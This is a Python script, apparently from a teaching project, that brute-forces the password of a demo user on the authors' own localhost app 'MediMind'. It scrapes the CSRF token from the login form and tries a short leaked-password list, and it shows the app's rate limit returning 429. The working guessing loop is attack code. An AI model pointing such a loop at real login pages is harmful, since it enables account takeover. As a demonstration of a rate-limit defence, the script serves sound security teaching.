# BRUTE-FORCE DEMO (new concept 2). Only for our own app on localhost.
# It guesses sara's password from a list, like an attacker with a leaked-password list.
# Run it while MediMind is running:   python attack/brute_force.py
#   RATE_LIMIT_ON=0 -> it tries every password and finds the right one (attack works)
#   RATE_LIMIT_ON=1 -> after 5 tries MediMind answers 429 Too Many Requests (blocked)

import http.cookiejar
import os
import re
import urllib.error
import urllib.parse
import urllib.request

from dotenv import load_dotenv

load_dotenv()
LOGIN_URL = "http://localhost:5000/login"

# A "leaked password list". We add sara's real demo password at the end to show
# what happens when the attacker's list contains it.
guesses = ["123456", "password", "qwerty123", "sara2026", "iloveyou",
           "welcome-to-ukh", "summer-2026!", "football-fan-99",
           os.environ.get("DEMO_PASSWORD", "not-set")]

# MediMind's cookie is Secure. Browsers still send Secure cookies to localhost,
# but Python's cookie jar does not, so we tell it to act like a browser here.
class LocalhostPolicy(http.cookiejar.DefaultCookiePolicy):
    def return_ok_secure(self, cookie, request):
        return True


# a cookie jar, so the script keeps its session like a browser does
jar = http.cookiejar.CookieJar(policy=LocalhostPolicy())
browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

for number, guess in enumerate(guesses, start=1):
    # read the CSRF token from the login form first (CSRF is ON in normal use)
    page = browser.open(LOGIN_URL).read().decode()
    token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
    form = urllib.parse.urlencode({"username": "sara", "password": guess,
                                   "csrf_token": token}).encode()
    try:
        reply = browser.open(LOGIN_URL, form)
        if "/dashboard" in reply.geturl():
            print(f"Try {number}: FOUND sara's password: {guess[:4]}****  (logged in)")
            break
    except urllib.error.HTTPError as error:
        if error.code == 429:
            print(f"Try {number}: 429 Too Many Requests - BLOCKED by the rate limit")
            break
        print(f"Try {number}: wrong ({error.code})")
